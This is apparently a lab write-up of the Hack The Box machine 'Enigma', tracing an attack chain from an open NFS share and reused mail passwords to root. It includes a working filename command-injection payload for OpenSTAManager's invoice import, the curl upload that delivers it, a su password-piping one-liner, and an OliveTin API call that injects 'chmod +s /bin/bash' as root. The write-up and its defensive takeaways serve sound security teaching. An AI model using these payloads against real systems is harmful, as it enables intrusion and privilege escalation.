# Enigma: Technical Writeup (Public Copy)

**Target:** HTB Enigma, Linux (OpenSSH, nginx, Postfix and Dovecot, MariaDB, NFS, OliveTin) · **Authorized lab exercise only**
**Chain:** a world-readable NFS onboarding share, a webmail password reused from it, a second mailbox holding the support portal administrator login, an OpenSTAManager ZIP import that ran a shell command through a P7M filename, database credentials exposing a crackable password hash, and a root-run OliveTin action that interpolated a password argument into a shell line.

> Public writeups supplied the route. Every step below was re-executed against the assigned lab host. Credentials and flags are redacted.

## 1. Reconnaissance

Seven ports answered on the external interface: 22 (SSH), 80 (HTTP), 110 and 995 (POP3), 143 and 993 (IMAP), plus rpcbind and an NFS export discovered on the second pass. Port 1337 that writeups mention is not externally visible at all, because it is bound to loopback on the host.

The IP serves a small corporate site for a company that sells "intelligence solutions". Directory and vhost sweeps are more productive than the site itself: `support_001.enigma.htb` answers as a separate application, and `mail001.enigma.htb` hosts webmail. The support vhost is an **OpenSTAManager** installation, a name that matters later.

One practical note about scanning this host: results flip between open and filtered between runs. A full connect scan returned every port open while a service scan minutes later reported the same ports filtered. The tunnel was healthy the whole time (ping at zero loss), so the lesson is to re-scan rather than to trust a single contradictory result.

## 2. The share, and why the PDF was optional

`rpcbind` on 111 and NFS on 2049 are both reachable. Asking mountd for its export table returns one entry:

```
/srv/nfs/onboarding  ->  hosts: *
```

The onboarding directory is offered to every host, and per the writeups it contains `New_Employee_Access.pdf` with a new starter's webmail password in clear text.

Mounting it needs root on the attacking host, and there was none available in this environment:

- `sudo` requires an interactive password
- `nfs-common` is not installed, so `mount.nfs` and `showmount` are absent
- the export is offered to `*`, so it is only readable through a privileged mount

A userspace client is the obvious workaround, so I wrote one: raw ONC RPC over TCP, rpcbind `GETPORT` to find mountd, `MOUNT` for the root file handle, then `LOOKUP` and `READ` from NFSv3. It authenticated with `AUTH_UNIX`, which is what mountd expects, and it reproduced the export table exactly. The mount itself still failed with `MNT3ERR_ACCES`.

That error is not a permission problem in the export table. An NFS server rejects requests that do not originate from a reserved port (below 1024) unless the export is marked `insecure`, and binding a reserved port requires privilege on the client. The control exists precisely to stop what I was doing. The route around it is the credential path the document feeds, not the document.

## 3. Mail is the easier door

The onboarding credentials work directly against IMAPS. Rather than guess, the first mailbox read is structured: authenticate, select `INBOX`, fetch the header set for every message, and only then fetch full bodies.

The first account has a single welcome message from a colleague. More useful is that the colleague used the **same temporary password** for her own mailbox, which is a pattern that shows up constantly in real onboarding. Her inbox contains one message with the support portal administrator login in clear text.

Three credential hops, no exploit:

| Hop | Source | What it bought |
|---|---|---|
| Onboarding document | NFS share | webmail password for the new starter |
| That mailbox | sender reuse | the colleague's mailbox |
| That mailbox | support access request | OpenSTAManager administrator login |

## 4. Foothold: the import handler

The portal reports **OpenSTAManager 2.9.8**. The purchase invoice module loads the electronic invoice import plugin (`importFE`), and the plugin's save operation does this:

```php
$temp_name = $_FILES['blob']['tmp_name'];
$name = $_FILES['blob']['name'];
if (string_ends_with($name, '.zip')) {
    // extract every entry using its archive name
}
...
exec('openssl smime -verify -noverify -in "'.$file.'" -inform DER -out "'.$out.'"');
```

Two decisions combine badly. The extractor writes archive entries using the names stored inside the archive, and the verification step builds a shell command by concatenating one of those names between double quotes. A filename containing `"` ends the argument.

The payload entry name:

```
invoice.p7m";<command>;echo ".p7m
```

The trailing `echo "` reopens the quote so the rest of the original command line still parses, and the command runs with the application's privileges. Two constraints on the command itself:

1. **No slashes.** The value sits inside a filename, and the extractor will not create a path with a separator, so the command has to change directory first: `cd files && ...`.
2. **`.p7m` suffix.** The plugin only verifies entries that look like a signed document, which is also what triggers the vulnerable call.

The upload is a normal authenticated multipart request against the plugin action:

```bash
curl -F "blob=@exploit.zip;filename=exploit.zip" \
  "http://support_001.enigma.htb/actions.php?id_module=15&id_plugin=19&op=save"
```

The response can be a 500 or an empty body and still succeed: the command has already run by the time the verification fails. Confirmation is a request to the written file, which returns `uid=33(www-data)`.

## 5. From www-data to a second account

`config.inc.php` in the application root holds the database credentials in plain text, and the web user can read it. The user table has two rows, both bcrypt:

```
$2y$10$...   admin
$2y$10$...   haris
```

The second hash cracks against a standard word list in about twenty seconds at 32 hashes per second. That is the whole argument for bcrypt with a real cost factor, and the whole argument against a password that appears early in a common list.

The account's local password is the same value, which is the reuse that turns an application credential into a host credential. SSH accepts public keys only, so the pivot is `su` from the web shell. Two details matter:

- `su` needs a controlling terminal. Feeding the password through a pipe fails with `Authentication failure`, because the write arrives before the prompt exists.
- The working pattern is `script` for the pseudo terminal plus a delay: `(sleep 2; echo '<password>'; sleep 2) | script -qc "su haris -c 'id'" /dev/null`.

That returns `uid=1000(haris)`. The user flag is in his home directory.

## 6. Root: an automation service that trusts its own arguments

Local enumeration finds OliveTin 3000.10.0 on `127.0.0.1:1337`, running as root from `/usr/local/bin/OliveTin`. Three separate weaknesses make it the end of the chain.

**It is reachable only by some users.** The web shell as www-data times out against port 1337, while the same request from the haris account returns HTTP 200. A uid-based packet filter is the reason the box needs the second account at all.

**Guests can execute actions.** `/etc/OliveTin/config.yaml` sets `authRequireGuestsToLogin: false` with no local users defined, so every action is available without authentication.

**One action interpolates a password argument into a shell string.**

```yaml
- title: Backup Database
  id: backup_database
  shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
```

The `db_pass` argument is declared `type: password`, which is a UI hint, not a filter. Its value lands inside single quotes, so a quote in the value ends the password field and everything after it is a new command, executed as root because the service runs as root.

Two API details cost time and are worth recording:

- `POST /api/StartAction` accepts the request and then answers `action with ID  not found`, because it does not populate `actionId` from this body shape. The route that behaves as documented is `POST /api/olivetin.api.v1.OliveTinApiService/StartActionAndWait`.
- `arguments` is a list of `{name, value}` objects, not a map. A map returns `unmarshal message ... unexpected token {`, and a list with the wrong field names returns the same misleading "not found".

The working call:

```bash
curl -X POST "http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait" \
  -H 'Content-Type: application/json' \
  -d '{"actionId":"backup_database","arguments":[
       {"name":"db_user","value":"backup_svc"},
       {"name":"db_pass","value":"x'\''; chmod +s /bin/bash; #"},
       {"name":"db_name","value":"production"}]}'
```

`mysqldump` prints its usage text because the password it received is nonsense, and the injected command runs regardless. `/bin/bash -p` then reports `euid=0(root)`, and the root flag is readable.

## 7. Defensive takeaways

- **Treat onboarding documents as credentials.** A password in a PDF on a share is a password on a billboard. Provision accounts through a workflow with single-use tokens.
- **Restrict NFS exports by host**, and remember that `*` in the export table is a statement of intent, not a security boundary.
- **Never build a shell command from a filename.** Archive entry names are attacker controlled by definition, and so are uploaded document names. Use argument arrays and verify documents out of process.
- **Stage extracted content under a generated name**, never the name from the archive.
- **Keep secrets out of the web root** and run the application with a database account that can read only what it needs.
- **Do not reuse application passwords for local accounts.** The hash was crackable, but the reuse is what made it a host compromise rather than a portal compromise.
- **Automation panels are remote code execution as a feature.** They must require authentication, run as an unprivileged account, and execute actions without a shell. A `password` field type is presentation, not validation.
- **A uid-based packet filter is not an authorization boundary.** It shaped the attack path here, and nothing more.

## Evidence handling

Flags were stored only in the local workspace and submitted through the authorized lab interface. No credential or flag value appears in this document. The web shell, the setuid copy of bash and every temporary file created during the engagement were removed at the end of the exercise.